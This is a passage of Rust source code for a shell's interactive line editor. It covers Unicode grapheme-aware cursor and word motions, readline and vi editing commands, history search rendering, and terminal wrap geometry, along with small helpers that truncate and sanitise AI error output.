        let prefix = &self.buffer[..self.history_prefix_len.unwrap_or(0)];
        if let Some(entry) = history.prev_prefix(prefix) {
            self.vertical_goal = None;
            // An empty draft is still a draft. Save it exactly once, before
            // replacing the buffer, even when the caret is in its middle.
            let edits = std::mem::take(&mut self.edits);
            self.history_draft
                .get_or_insert_with(|| (std::mem::take(&mut self.buffer), self.cursor, edits));
            self.buffer = entry.to_string();
            self.cursor = self.buffer.len();
        }
    }

    fn next_history(&mut self, history: &mut History) {
        if self.history_draft.is_none() {
            // Down on the current input is a no-op, not "replace with an
            // empty saved buffer" when no history traversal has begun.
            return;
        }
        self.vertical_goal = None;
        let prefix = &self.buffer[..self.history_prefix_len.unwrap_or(0)];
        if let Some(entry) = history.next_prefix(prefix) {
            self.edits = Edits::default();
            self.buffer = entry.to_string();
            self.cursor = self.buffer.len();
        } else if let Some((buffer, cursor, edits)) = self.history_draft.take() {
            self.history_prefix_len = None;
            self.edits = edits;
            self.buffer = buffer;
            self.cursor = cursor;
        }
    }

    /// Normal-mode commands address a character, not the insertion position
    /// past a nonempty line. Derive the endpoint from grapheme boundaries rather
    /// than subtracting one byte after a deletion or a history replacement.
    fn clamp_vi_normal_cursor(&mut self) {
        self.cursor = self.grapheme_start_at_cursor();
        if self.at_line_end() && !self.at_line_start() {
            self.move_left();
        }
    }

    fn move_right(&mut self) {
        if self.cursor < self.buffer.len() {
            self.cursor = self.next_grapheme_boundary();
        }
    }

    fn move_left(&mut self) {
        if self.cursor > 0 {
            self.cursor = self.prev_grapheme_boundary();
        }
    }

    fn prev_grapheme_boundary(&self) -> usize {
        self.prev_grapheme_boundary_from(self.cursor)
    }

    // Supply complete context without iterating from byte zero on every key.
    // GraphemeCursor starts at the caret and only examines the context required
    // by Unicode (e.g. preceding regional indicators or an emoji ZWJ chain).
    // The caret is a UTF-8 boundary; a complete buffer cannot need another chunk.
    fn next_grapheme_boundary(&self) -> usize {
        self.next_grapheme_boundary_from(self.cursor)
    }

    fn next_grapheme_boundary_from(&self, pos: usize) -> usize {
        GraphemeCursor::new(pos, self.buffer.len(), true)
            .next_boundary(&self.buffer, 0)
            .expect("complete editor buffer at a UTF-8 boundary")
            .unwrap_or(self.buffer.len())
    }

    fn at_line_start(&self) -> bool {
        self.cursor == 0 || self.buffer.as_bytes()[self.cursor - 1] == b'\n'
    }

    fn at_line_end(&self) -> bool {
        self.cursor == self.buffer.len() || self.buffer.as_bytes()[self.cursor] == b'\n'
    }

    fn last_line_start(&self) -> usize {
        match self.buffer[..self.cursor].rfind('\n') {
            Some(pos) => pos + 1,
            None => 0,
        }
    }

    fn current_line_end(&self) -> usize {
        match self.buffer[self.cursor..].find('\n') {
            Some(pos) => self.cursor + pos,
            None => self.buffer.len(),
        }
    }

    fn is_word_gap(c: char) -> bool {
        c.is_whitespace() || c == '/'
    }

    fn forward_word_end(&self) -> usize {
        let start = self.grapheme_start_at_cursor();
        start + word_end(&self.buffer[start..], Self::is_word_gap)
    }

    fn prev_word_boundary(&self) -> usize {
        // Include complete context if insertion left the caret inside a cluster.
        let start = self.grapheme_start_at_cursor();
        let end = if start == self.cursor {
            self.cursor
        } else if self.buffer[start..].starts_with(Self::is_word_gap) {
            return start;
        } else {
            self.next_grapheme_boundary()
        };
        Self::previous_word_start(&self.buffer[..end])
    }

    fn previous_word_start(text: &str) -> usize {
        // A trailing slash belongs to the preceding path component.
        // Stopping just after it would make the next Ctrl-W a no-op.
        text.grapheme_indices(true)
            .rev()
            .skip_while(|(_, g)| g.starts_with(char::is_whitespace))
            .skip_while(|(_, g)| g.starts_with('/'))
            .find(|(_, g)| g.starts_with(Self::is_word_gap))
            .map_or(0, |(offset, g)| offset + g.len())
    }

    fn next_word_boundary(&self) -> usize {
        let start = self.grapheme_start_at_cursor();
        // A delimiter and its combining marks move as one unit. Classify by
        // the base character to preserve path/whitespace word semantics.
        let mut found_sep = false;
        for (offset, g) in self.buffer[start..].grapheme_indices(true) {
            if g.starts_with(Self::is_word_gap) {
                found_sep = true;
            } else if found_sep {
                return start + offset;
            }
        }
        self.buffer.len()
    }

    fn delete_char(&mut self) {
        if self.cursor < self.buffer.len() {
            self.remove_range(
                self.grapheme_start_at_cursor(),
                self.next_grapheme_boundary(),
            );
        }
    }

    fn grapheme_start_at_cursor(&self) -> usize {
        self.grapheme_start_at(self.cursor)
    }

    fn grapheme_start_at(&self, pos: usize) -> usize {
        let mut cursor = GraphemeCursor::new(pos, self.buffer.len(), true);
        if cursor
            .is_boundary(&self.buffer, 0)
            .expect("complete editor buffer at a UTF-8 boundary")
        {
            pos
        } else {
            cursor
                .prev_boundary(&self.buffer, 0)
                .expect("complete editor buffer at a UTF-8 boundary")
                .unwrap_or(0)
        }
    }

    fn grapheme_end_at(&self, pos: usize) -> usize {
        if self.grapheme_start_at(pos) == pos {
            pos
        } else {
            self.next_grapheme_boundary_from(pos)
        }
    }

    // Readline case changes and transposition use alphanumeric words.
    // Keep punctuation, adjacent combining marks and other lines intact.
    fn next_alphanumeric_word(&self) -> Option<std::ops::Range<usize>> {
        let start = self.grapheme_start_at_cursor();
        let line = &self.buffer[start..self.current_line_end()];
        let mut clusters = line.grapheme_indices(true);
        let (first, _) = clusters.find(|(_, g)| g.starts_with(char::is_alphanumeric))?;
        let end = clusters
            .find(|(_, g)| !g.starts_with(char::is_alphanumeric))
            .map_or(line.len(), |(i, _)| i);
        Some(start + first..start + end)
    }

    fn change_word_case(&mut self, case: WordCase) {
        let Some(range) = self.next_alphanumeric_word() else {
            return;
        };
        let word = &self.buffer[range.clone()];
        let replacement = match case {
            WordCase::Upper => word.to_uppercase(),
            WordCase::Lower => word.to_lowercase(),
            WordCase::Capitalize => {
                let first = word.graphemes(true).next().unwrap();
                // Greek final sigma needs the preceding letter for context.
                // Lowercasing can also change the first cluster's byte length.
                let mut result = word.to_lowercase();
                let prefix_len = result.graphemes(true).next().unwrap().len();
                result.replace_range(..prefix_len, &first.to_uppercase());
                result
            }
        };
        // Unicode case conversion can change both byte and grapheme counts.
        let end = range.start + replacement.len();
        self.buffer.replace_range(range, &replacement);
        self.cursor = self.grapheme_end_at(end);
    }

    fn transpose_words(&mut self) {
        fn last_word(text: &str) -> Option<std::ops::Range<usize>> {
            let mut clusters = text.grapheme_indices(true).rev();
            let (last, g) = clusters.find(|(_, g)| g.starts_with(char::is_alphanumeric))?;
            let start = clusters
                .find(|(_, g)| !g.starts_with(char::is_alphanumeric))
                .map_or(0, |(i, g)| i + g.len());
            Some(start..last + g.len())
        }

        let start = self.last_line_start();
        let end = self
            .next_alphanumeric_word()
            .map_or_else(|| self.current_line_end(), |r| r.end);
        let line = &self.buffer[start..end];
        let Some(right) = last_word(line) else { return };
        let Some(left) = last_word(&line[..right.start]) else {
            return;
        };
        let mut swapped = String::with_capacity(right.end - left.start);
        swapped.push_str(&line[right.clone()]);
        swapped.push_str(&line[left.end..right.start]);
        swapped.push_str(&line[left.start..left.end]);
        self.buffer
            .replace_range(start + left.start..start + right.end, &swapped);
        self.cursor = self.grapheme_end_at(start + right.end);
    }

    fn delete_horizontal_space(&mut self) {
        // Readline deletes spaces and tabs without changing the kill ring.
        // Count only single-byte clusters, never a space with combining marks.
        if self.grapheme_start_at_cursor() != self.cursor {
            return;
        }
        let blank = |g: &&str| matches!(*g, " " | "\t");
        let (left, right) = self.buffer.split_at(self.cursor);
        let start = self.cursor - left.graphemes(true).rev().take_while(blank).count();
        let end = self.cursor + right.graphemes(true).take_while(blank).count();
        if start != end {
            self.remove_range(start, end);
        }
    }

    fn transpose_graphemes(&mut self) {
        // At EOL transpose the last two clusters. Never move a line break
        // into an adjacent command, even from a caret inside a cluster.
        let end = if self.at_line_end() {
            self.cursor
        } else {
            self.next_grapheme_boundary()
        };
        let middle = self.prev_grapheme_boundary_from(end);
        let start = self.prev_grapheme_boundary_from(middle);
        if start == middle || self.buffer[start..end].contains(['\n', '\r']) {
            return;
        }
        let mut swapped = String::with_capacity(end - start);
        swapped.push_str(&self.buffer[middle..end]);
        swapped.push_str(&self.buffer[start..middle]);
        self.buffer.replace_range(start..end, &swapped);
        self.cursor = self.grapheme_end_at(end);
    }

    fn kill_to(&mut self, target: usize, consecutive: bool) {
        if target == self.cursor {
            return;
        }
        let start = self.grapheme_start_at(self.cursor.min(target));
        let end = self.grapheme_end_at(self.cursor.max(target));
        let cut = &self.buffer[start..end];
        // Consecutive kills form a single yank in the original text order.
        self.kills.add(cut, consecutive, target < self.cursor);
        self.remove_range(start, end);
        self.last_was_kill = self.cursor == start;
    }

    fn yank(&mut self, cycle: bool) {
        let (range, text) = if cycle {
            let Some(range) = self.last_yank.take() else {
                return;
            };
            if self.buffer.get(range.clone()) != self.kills.current() {
                return;
            }
            (range, self.kills.rotate())
        } else {
            let start = self.grapheme_start_at_cursor();
            (
                start..start,
                self.kills.current().filter(|text| is_editable_text(text)),
            )
        };
        let Some(text) = text else {
            return;
        };
        let start = range.start;
        self.buffer.replace_range(range, text);
        let end = start + text.len();
        self.cursor = self.grapheme_end_at(end);
        // The visible caret can move past a suffix that joined the inserted
        // grapheme. Remember exactly which bytes belong to the yank.
        self.last_yank = Some(start..end);
    }

    /// Keep edits atomic even if completion or insertion joined the two
    /// graphemes surrounding the caret.
    fn delete_grapheme_range(&mut self, start: usize, end: usize) {
        if start != end {
            self.remove_range(self.grapheme_start_at(start), self.grapheme_end_at(end));
        }
    }

    fn remove_range(&mut self, start: usize, end: usize) {
        self.buffer.drain(start..end);
        // Removing a separator can join the surviving neighbors into a cluster.
        self.cursor = self.grapheme_start_at(start);
    }

    fn delete_previous_grapheme(&mut self) {
        let start = self.prev_grapheme_boundary();
        // Insertion or completion can join neighboring graphemes and leave
        // the byte caret inside one (notably regional indicators). Never
        // delete just the prefix of that newly formed grapheme.
        self.remove_range(start, self.grapheme_end_at(self.cursor));
    }

    // Multiline cursor movement

    fn move_cursor_up(&mut self) {
        let line_start = self.last_line_start();
        if line_start == 0 {
            return;
        }
        let prev_nl = self.buffer[..line_start - 1]
            .rfind('\n')
            .map(|p| p + 1)
            .unwrap_or(0);
        self.move_to_line(prev_nl, line_start - 1);
    }

    fn move_cursor_down(&mut self) {
        let Some(next_nl) = self.buffer[self.cursor..].find('\n') else {
            return;
        };
        let next_line_start = self.cursor + next_nl + 1;
        let next_line_end = self.buffer[next_line_start..]
            .find('\n')
            .map(|p| next_line_start + p)
            .unwrap_or(self.buffer.len());
        self.move_to_line(next_line_start, next_line_end);
    }

    // Short lines and wide glyphs can prevent reaching the desired column.
    // Remember it through the next vertical motion in either direction.
    fn move_to_line(&mut self, start: usize, end: usize) {
        let goal = self.vertical_goal.unwrap_or_else(|| {
            display_width_raw(&self.buffer[self.last_line_start()..self.cursor])
        });
        self.vertical_goal = Some(goal);
        let mut current_col = 0;
        self.cursor = start;
        for grapheme in self.buffer[start..end].graphemes(true) {
            if current_col >= goal {
                break;
            }
            current_col += grapheme_width(grapheme);
            self.cursor += grapheme.len();
        }
    }

    // Vi word movement helpers

    fn vi_word_forward(&mut self) {
        let start = self.grapheme_start_at_cursor();
        let mut graphemes = self.buffer[start..].grapheme_indices(true).peekable();
        // Match `e`: a cluster with non-whitespace content is a word unit.
        // In particular, never stop between a space and its combining marks.
        while graphemes
            .peek()
            .is_some_and(|(_, g)| !g.chars().all(char::is_whitespace))
        {
            graphemes.next();
        }
        while graphemes
            .peek()
            .is_some_and(|(_, g)| g.chars().all(char::is_whitespace))
        {
            graphemes.next();
        }
        self.cursor = graphemes
            .next()
            .map_or(self.buffer.len(), |(offset, _)| start + offset);
    }

    fn vi_word_backward(&mut self) {
        // Include the whole cluster if insertion left an interior caret, but
        // do not scan the unrelated suffix after the caret on every `b`.
        let end = if self.grapheme_start_at_cursor() == self.cursor {
            self.cursor
        } else {
            self.next_grapheme_boundary()
        };
        let mut graphemes = self.buffer[..end].grapheme_indices(true).rev().peekable();
        while let Some(&(offset, g)) = graphemes.peek() {
            if !g.chars().all(char::is_whitespace) {
                break;
            }
            self.cursor = offset;
            graphemes.next();
        }
        while let Some(&(offset, g)) = graphemes.peek() {
            if g.chars().all(char::is_whitespace) {
                break;
            }
            self.cursor = offset;
            graphemes.next();
        }
    }

    fn vi_word_end(&mut self) {
        if self.cursor >= self.buffer.len() {
            return;
        }
        let start = self.next_grapheme_boundary();
        let mut chars = self.buffer[start..].grapheme_indices(true).peekable();
        while let Some(&(offset, ch)) = chars.peek() {
            if !ch.chars().all(char::is_whitespace) {
                break;
            }
            // If no word remains, `e` still reaches the final character
            // rather than leaving the cursor stuck before trailing spaces.
            self.cursor = start + offset;
            chars.next();
        }
        // Keep the start of the final character. A byte count after it is an
        // insertion point and made `e` followed by `x` delete the next space.
        while let Some(&(offset, ch)) = chars.peek() {
            if ch.chars().all(char::is_whitespace) {
                break;
            }
            self.cursor = start + offset;
            chars.next();
        }
    }

    fn prev_grapheme_boundary_from(&self, pos: usize) -> usize {
        GraphemeCursor::new(pos, self.buffer.len(), true)
            .prev_boundary(&self.buffer, 0)
            .expect("complete editor buffer at a UTF-8 boundary")
            .unwrap_or(0)
    }
}

enum KeyAction {
    Continue,
    Submit,
    Eof,
    Interrupt,
}

fn last_error_with_execution_output<F>(
    last_error: Option<(String, String, i32)>,
    execution_id: Option<&str>,
    include_extended_context: bool,
    load_output: F,
) -> Option<(String, String, i32)>
where
    F: FnOnce(&str) -> Option<String>,
{
    let mut last_error = last_error?;
    if !include_extended_context {
        return Some(last_error);
    }
    let Some(execution_id) = execution_id else {
        return Some(last_error);
    };
    let Some(output) = load_output(execution_id).filter(|output| !output.is_empty()) else {
        return Some(last_error);
    };

    last_error.1 = bounded_ai_execution_output(output);
    Some(last_error)
}

fn bounded_ai_execution_output(output: String) -> String {
    if output.len() <= MAX_AI_EXECUTION_OUTPUT_BYTES {
        return output;
    }

    let retained_budget =
        MAX_AI_EXECUTION_OUTPUT_BYTES.saturating_sub(AI_OUTPUT_TRUNCATION_MARKER.len());
    let head_budget = retained_budget / 2;
    let tail_budget = retained_budget - head_budget;

    let mut head_end = head_budget;
    while !output.is_char_boundary(head_end) {
        head_end -= 1;
    }
    let mut tail_start = output.len() - tail_budget;
    while !output.is_char_boundary(tail_start) {
        tail_start += 1;
    }

    let mut bounded = String::with_capacity(MAX_AI_EXECUTION_OUTPUT_BYTES);
    bounded.push_str(&output[..head_end]);
    bounded.push_str(AI_OUTPUT_TRUNCATION_MARKER);
    bounded.push_str(&output[tail_start..]);
    bounded
}

fn format_ai_error(error: &str) -> String {
    use std::fmt::Write as _;

    let mut clean = String::new();
    let mut in_escape = false;
    for ch in error.chars() {
        if in_escape {
            if ch.is_ascii_alphabetic() {
                in_escape = false;
            }
            continue;
        }
        if ch == '\x1b' {
            in_escape = true;
        } else if crate::terminal_text::is_terminal_ambiguous(ch) {
            if ch.is_whitespace() {
                clean.push(' ');
            } else if u32::from(ch) <= 0x7f {
                let _ = write!(clean, "\\x{:02x}", u32::from(ch));
            } else {
                let _ = write!(clean, "\\u{{{:x}}}", u32::from(ch));
            }
        } else {
            clean.push(ch);
        }
        if clean.chars().count() >= 240 {
            break;
        }
    }
    let detail = clean.split_whitespace().collect::<Vec<_>>().join(" ");
    if detail.is_empty() {
        "AI error: request failed".to_string()
    } else {
        format!("AI error: {}", detail)
    }
}

/// Compute indentation depth for auto-indent in multiline editing.
fn compute_indent(buffer: &str) -> usize {
    let tokens = crate::parser::lexer::tokenize_lenient(buffer);
    let mut depth: i32 = 0;
    use crate::parser::lexer::Token;
    for t in &tokens {
        match &t.token {
            Token::LBrace | Token::LParen => depth += 1,
            Token::RBrace | Token::RParen => depth -= 1,
            Token::Word(w) => match w.as_str() {
                "do" | "then" => depth += 1,
                "done" | "fi" | "esac" => depth -= 1,
                _ => {}
            },
            _ => {}
        }
    }
    depth.max(0) as usize
}

fn is_editable_text(text: &str) -> bool {
    text.chars()
        .all(|ch| ch == '\n' || !crate::terminal_text::is_terminal_ambiguous(ch))
}

fn word_end(text: &str, gap: fn(char) -> bool) -> usize {
    text.grapheme_indices(true)
        .skip_while(|(_, g)| g.starts_with(gap))
        .find(|(_, g)| g.starts_with(gap))
        .map_or(text.len(), |(index, _)| index)
}

fn page_selection(key: KeyCode, selected: usize, count: usize, page: usize) -> Option<usize> {
    let last = count.saturating_sub(1);
    match key {
        KeyCode::Home => Some(0),
        KeyCode::End => Some(last),
        KeyCode::PageUp => Some(selected.saturating_sub(page)),
        KeyCode::PageDown => Some((selected + page).min(last)),
        _ => None,
    }
}

fn pop_grapheme(text: &mut String) -> bool {
    let Some((start, _)) = text.grapheme_indices(true).next_back() else {
        return false;
    };
    text.truncate(start);
    true
}

/// Return the visible query and the caret's column within it. Reserve
/// room on both sides when clipped, giving spare space back to the other
/// side near either end. The caret never counts bytes in place of cells.
fn history_query_window(query: &str, cursor: usize, max_width: usize) -> (String, usize) {
    if cursor == query.len() || max_width == 0 {
        return history_query_tail(query, max_width);
    }
    let suffix = &query[cursor..];
    let mut reserve = 0;
    for cluster in suffix.graphemes(true) {
        let width = grapheme_width(cluster);
        if reserve > 0 && reserve + width >= max_width.div_ceil(2) {
            reserve += 1; // trailing ellipsis
            break;
        }
        reserve += width;
    }
    let left = max_width
        .saturating_sub(reserve)
        .max(usize::from(cursor > 0));
    let (mut display, caret) = history_query_tail(&query[..cursor], left);
    display.push_str(&history_panel_text(suffix, max_width - caret).0);
    (display, caret)
}

/// Clip the text before the query caret at a grapheme boundary.
fn history_query_tail(query: &str, max_width: usize) -> (String, usize) {
    if max_width == 0 {
        return (String::new(), 0);
    }
    let mut start = query.len();
    let mut width = 0;
    for (offset, cluster) in query.grapheme_indices(true).rev() {
        let size = grapheme_width(cluster);
        if width + size + usize::from(offset > 0) > max_width {
            break;
        }
        width += size;
        start = offset;
    }
    // Keyboard and paste paths accept only safe inline text.
    if start == 0 {
        (query.to_owned(), width)
    } else {
        (format!("…{}", &query[start..]), width + 1)
    }
}

/// Scroll a long command just far enough to expose the last query hit.
/// Keep the full text and source scalar positions untouched for recall.
fn history_result_fragments(
    value: &str,
    hits: &[usize],
    max_width: usize,
) -> (Vec<(String, bool)>, usize) {
    let prefix = || history_panel_fragments(value, hits, max_width);
    let Some(&last) = hits.last() else {
        return prefix();
    };
    // The usual short ASCII preview already includes every hit. Check
    // the following byte too, in case the hit starts a wider cluster.
    let probe = (last + 2).min(value.len());
    if probe <= max_width
        && value.as_bytes()[..probe]
            .iter()
            .all(|b| (b' '..=b'~').contains(b))
    {
        return prefix();
    }

    let byte = if value.as_bytes()[..last].is_ascii() {
        last
    } else {
        value.char_indices().nth(last).unwrap().0
    };
    let end = GraphemeCursor::new(byte, value.len(), true)
        .next_boundary(value, 0)
        .expect("complete history entry")
        .unwrap_or(value.len());
    let mut width = usize::from(end < value.len()); // trailing ellipsis
    let mut start = end;
    let mut skipped = last + value[byte..end].chars().count();
    for (offset, cluster) in value[..end].grapheme_indices(true).rev() {
        width += if crate::terminal_text::is_safe_inline(cluster) {
            grapheme_width(cluster)
        } else {
            display_width_raw(&crate::terminal_text::escape_inline(cluster, usize::MAX))
        };
        if width + usize::from(offset != 0) > max_width {
            break;
        }
        // The forward renderer reserves a cell whenever more text follows,
        // even for a standalone combining mark after a newline.
        width = width.max(1);
        start = offset;
        skipped -= cluster.chars().count();
    }
    if start == 0 || start == end {
        return prefix();
    }
    let visible: Vec<_> = hits[hits.partition_point(|&hit| hit < skipped)..]
        .iter()
        .map(|hit| hit - skipped)
        .collect();
    let (mut fragments, used) = history_panel_fragments(&value[start..], &visible, max_width - 1);
    fragments.insert(0, ("…".to_owned(), false));
    (fragments, used + 1)
}

/// Keep graphemes together when truncating and highlighting. The fuzzy
/// search returns source scalar indices, even when a control character
/// expands to a visible escape in the panel.
fn history_panel_fragments(
    value: &str,
    mut matched_indices: &[usize],
    max_width: usize,
) -> (Vec<(String, bool)>, usize) {
    use std::borrow::Cow;
    let mut fragments: Vec<(String, bool)> = Vec::new();
    // The next printable byte after the last displayed ASCII character
    // proves it isn't followed by a combining mark. Never scan more than
    // a screenful just to decide how to render a long command.
    let width = value.len().min(max_width);
    if value.as_bytes()[..value.len().min(width.saturating_add(1))]
        .iter()
        .all(|b| (b' '..=b'~').contains(b))
    {
        let truncated = width < value.len() && width > 0;
        let end = width - usize::from(truncated);
        let mut start = 0;
        for &hit in matched_indices.iter().take_while(|&&i| i < end) {
            if hit > start {
                fragments.push((value[start..hit].to_owned(), false));
            }
            if let Some((run, true)) = fragments.last_mut() {
                run.push(char::from(value.as_bytes()[hit]));
            } else {
                fragments.push((value[hit..hit + 1].to_owned(), true));
            }
            start = hit + 1;
        }
        if start < end {
            fragments.push((value[start..end].to_owned(), false));
        }
        if truncated {
            fragments.push(("…".to_owned(), false));
        }
        return (fragments, width);
    }
    let mut width = 0;
    let mut index = 0;

    for (offset, cluster) in value.grapheme_indices(true) {
        let fragment = if crate::terminal_text::is_safe_inline(cluster) {
            Cow::Borrowed(cluster)
        } else {
            Cow::Owned(crate::terminal_text::escape_inline(cluster, usize::MAX))
        };
        let fragment_width = display_width_raw(&fragment);
        let reserve = usize::from(offset + cluster.len() < value.len());
        if width + fragment_width + reserve > max_width {
            if width < max_width {
                fragments.push(("…".to_string(), false));
                width += 1;
            }
            break;
        }
        width += fragment_width;
        // Matches arrive in source order. Consume each once and paint
        // adjacent hits in a single run, including whole combining clusters.
        index += cluster.chars().count();
        let mut matched = false;
        while matched_indices.first().is_some_and(|&i| i < index) {
            matched = true;
            matched_indices = &matched_indices[1..];
        }
        if let Some((run, _)) = fragments.last_mut().filter(|(_, hit)| *hit == matched) {
            run.push_str(&fragment);
        } else {
            fragments.push((fragment.into_owned(), matched));
        }
    }
    (fragments, width)
}

fn history_panel_text(value: &str, max_width: usize) -> (String, usize) {
    // Most menu names and labels fit in one row of printable ASCII.
    // Avoid allocating a separate escaped fragment for every letter.
    if value.len() <= max_width && value.bytes().all(|b| (b' '..=b'~').contains(&b)) {
        return (value.to_owned(), value.len());
    }
    let (fragments, width) = history_panel_fragments(value, &[], max_width);
    (
        fragments
            .into_iter()
            .map(|(fragment, _)| fragment)
            .collect(),
        width,
    )
}

/// Calculate display width of a string, stripping ANSI escape sequences.
fn display_width(s: &str) -> usize {
    painted_extent(0, s, usize::MAX)
}

/// Count occupied cells from the start of the logical line, including gaps
/// left when a wide character wraps before the last column.
fn painted_extent(start: usize, s: &str, columns: usize) -> usize {
    let mut pieces = s.split('\x1b');
    let mut width = raw_extent(start, pieces.next().unwrap_or_default(), columns);
    for piece in pieces {
        if let Some((_, text)) = piece.split_once(|c: char| c.is_ascii_alphabetic()) {
            width = raw_extent(width, text, columns);
        }
    }
    width
}

fn panel_remaining_width(term_width: u16, fixed_parts: &[&str]) -> usize {
    let fixed_width = fixed_parts.iter().map(|part| display_width(part)).sum();
    (term_width as usize).saturating_sub(fixed_width)
}

fn char_width(c: char) -> usize {
    if c == '\0' {
        return 0;
    }
    UnicodeWidthChar::width(c).unwrap_or(0)
}

/// Choose a window that keeps `selected` visible and near its centre.
fn centered_scroll_offset(selected: usize, total: usize, visible: usize) -> usize {
    if total == 0 || visible == 0 || visible >= total {
        return 0;
    }
    selected
        .min(total - 1)
        .saturating_sub(visible / 2)
        .min(total - visible)
}

/// Extra terminal rows a line of `width` display columns occupies beyond its
/// first, on a terminal `term_width` columns wide.
///
/// A line exactly as wide as the terminal stays on one row: the wrap is
/// pending until the next glyph arrives, which is also why the caller can add
/// these up per logical line without worrying about the `\r\n` that follows.
fn wrap_extra_rows(width: usize, term_width: u16) -> u16 {
    let columns = term_width.max(1) as usize;
    if width == 0 {
        0
    } else {
        ((width - 1) / columns).min(u16::MAX as usize) as u16
    }
}

/// Rows the cursor ends up below its starting row after printing `text` from
/// column 0: one per hard newline, plus the soft wraps of every over-wide
/// line. ANSI escapes are already excluded by `display_width`.
///
/// This is what the repaint bookkeeping must count. Counting hard newlines
/// alone under-shoots whenever a line exceeds the terminal width — the next
/// repaint's cursor-up then stops short of the top and every keystroke leaves
/// one more stale copy of the prompt on screen.
fn rows_consumed(text: &str, term_width: u16) -> u16 {
    let mut rows: u16 = 0;
    for (index, line) in text.split('\n').enumerate() {
        if index > 0 {
            rows = rows.saturating_add(1);
        }
        let line = line.strip_suffix('\r').unwrap_or(line);
        let width = painted_extent(0, line, usize::from(term_width.max(1)));
        rows = rows.saturating_add(wrap_extra_rows(width, term_width));
    }
    rows
}

fn row_visible(row: u16, last: u16, height: u16) -> bool {
    row <= last && last - row < height
}

// Stop at the last complete grapheme that fits on or before `last`. Include
// a hard line break only if its continuation prompt fits too.
fn input_prefix_end(
    buffer: &str,
    prompt_width: usize,
    cont_width: usize,
    columns: usize,
    last: u16,
) -> usize {
    let mut row = 0usize;
    let mut start = 0usize;
    for line in buffer.split('\n') {
        let mut extent = if start == 0 { prompt_width } else { cont_width };
        if row + extent.saturating_sub(1) / columns > usize::from(last) {
            return start.saturating_sub(1);
        }
        for (byte, cluster) in line.grapheme_indices(true) {
            extent = cluster_extent(extent, cluster, columns);
            if row + extent.saturating_sub(1) / columns > usize::from(last) {
                return start + byte;
            }
        }
        row += 1 + extent.saturating_sub(1) / columns;
        start += line.len() + 1;
    }
    buffer.len()
}

/// Materialize the caret's row before cancelling delayed terminal autowrap.
/// At an exactly full last line the final glyph leaves wrap pending; CHA alone
/// cancels that wrap on the previous row. Recording the next row in that case
/// makes the following repaint move up past the prompt.
fn position_repaint_cursor(
    out: &mut impl Write,
    rendered_lines: u16,
    cursor_row: u16,
    cursor_col: u16,
) -> io::Result<u16> {
    for _ in rendered_lines..cursor_row {
        out.queue(Print("\r\n"))?;
    }
    let rendered_lines = rendered_lines.max(cursor_row);
    let go_up = rendered_lines - cursor_row;
    if go_up > 0 {
        out.queue(MoveUp(go_up))?;
    }
    out.queue(MoveToColumn(cursor_col))?;
    Ok(rendered_lines)
}

/// Save the start of the editor after painting so scrolling caused by the
/// paint itself has already moved the prompt into its resulting row.
fn save_prompt_origin(
    out: &mut impl Write,
    last_rendered_line: u16,
    cursor_row: u16,
    cursor_col: u16,
    terminal_height: u16,
) -> io::Result<bool> {
    if last_rendered_line >= terminal_height {
        return Ok(false);
    }
    if cursor_col != 0 {
        out.queue(MoveToColumn(0))?;
    }
    if cursor_row != 0 {
        out.queue(MoveUp(cursor_row))?;
    }
    out.queue(cursor::SavePosition)?;
    if cursor_row != 0 {
        out.queue(MoveDown(cursor_row))?;
    }
    if cursor_col != 0 {
        out.queue(MoveToColumn(cursor_col))?;
    }
    Ok(true)
}

/// The input area's visual geometry, soft-wrap aware, relative to the row the
/// input starts on (the prompt's last line).
struct InputGeometry {
    /// Rows the printed input covers beyond its first: hard newlines plus the
    /// soft wraps of each composed line (prompt/continuation prefix + text,
    /// ghost included on the last line).
    extra_rows: u16,
    /// The caret's visual row, counted from the input's first row.
    cursor_row: u16,
    /// The caret's visual column after wrapping.
    cursor_col: u16,
}

fn input_geometry(
    prompt_last_width: usize,
    cont_width: usize,
    buffer: &str,
    cursor: usize,
    ghost: &str,
    term_width: u16,
) -> InputGeometry {
    let columns = usize::from(term_width.max(1));
    let mut extra_rows = 0usize;
    let mut cursor_row = 0;
    let mut cursor_col = 0;
    let mut start = 0;
    for line in buffer.split('\n') {
        let prefix = if start == 0 {
            prompt_last_width
        } else {
            extra_rows += 1;
            cont_width
        };
        let end = start + line.len();
        let mut extent = painted_extent(prefix, line, columns);
        if (start..=end).contains(&cursor) {
            let caret = if cursor == end {
                extent
            } else {
                let before = painted_extent(prefix, &buffer[start..cursor], columns);
                let next = buffer[cursor..end].chars().next().unwrap();
                glyph_start(before, char_width(next), columns)
            };
            cursor_row = extra_rows + caret / columns;
            cursor_col = caret % columns;
        }
        if end == buffer.len() {
            extent = painted_extent(extent, ghost, columns);
        }
        extra_rows += extent.saturating_sub(1) / columns;
        start = end + 1;
    }

    InputGeometry {
        extra_rows: extra_rows.min(u16::MAX as usize) as u16,
        cursor_row: cursor_row.min(u16::MAX as usize) as u16,
        cursor_col: cursor_col as u16,
    }
}

fn display_width_raw(s: &str) -> usize {
    raw_extent(0, s, usize::MAX)
}

fn glyph_start(position: usize, width: usize, columns: usize) -> usize {
    if width > 1 && width <= columns {
        let remaining = columns - position % columns;
        if width > remaining {
            return position + remaining;
        }
    }
    position
}

fn raw_extent(mut position: usize, s: &str, columns: usize) -> usize {
    if s.is_ascii() {
        return position + s.bytes().filter(|b| !b.is_ascii_control()).count();
    }
    for cluster in s.graphemes(true) {
        position = cluster_extent(position, cluster, columns);
    }
    position
}

fn cluster_extent(mut position: usize, cluster: &str, columns: usize) -> usize {
    let width = grapheme_width(cluster);
    if width > 1 {
        // Halfwidth kana plus a sound mark is a single editing unit,
        // but its two narrow glyphs can straddle a terminal margin.
        let first_width = char_width(cluster.chars().next().unwrap());
        position = glyph_start(position, first_width.min(width), columns);
    }
    position + width
}

// Use the width of the complete cluster so emoji modifiers don't add
// columns. Preserve the editor's zero-width policy for control characters.
fn grapheme_width(cluster: &str) -> usize {
    let first = cluster.chars().next().unwrap();
    if first.len_utf8() == cluster.len() || first.is_control() {
        char_width(first)
    } else {
        UnicodeWidthStr::width(cluster)
    }
}

/// Find the byte offset of the next word boundary in a suggestion string.
/// Word boundaries are spaces, tabs, or '/'. Includes trailing separator.
fn find_next_word_boundary(s: &str) -> usize {
    let separator = [' ', '\t', '/'];
    s.grapheme_indices(true)
        .skip_while(|(_, g)| g.starts_with(separator))
        .find(|(_, g)| g.starts_with(separator))
        .map_or(s.len(), |(index, g)| {
            if g.starts_with('\t') {
                index
            } else {
                index + g.len()
            }
        })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::completer::CompletionKind;

    fn vi_test_editor(
        buffer: &str,
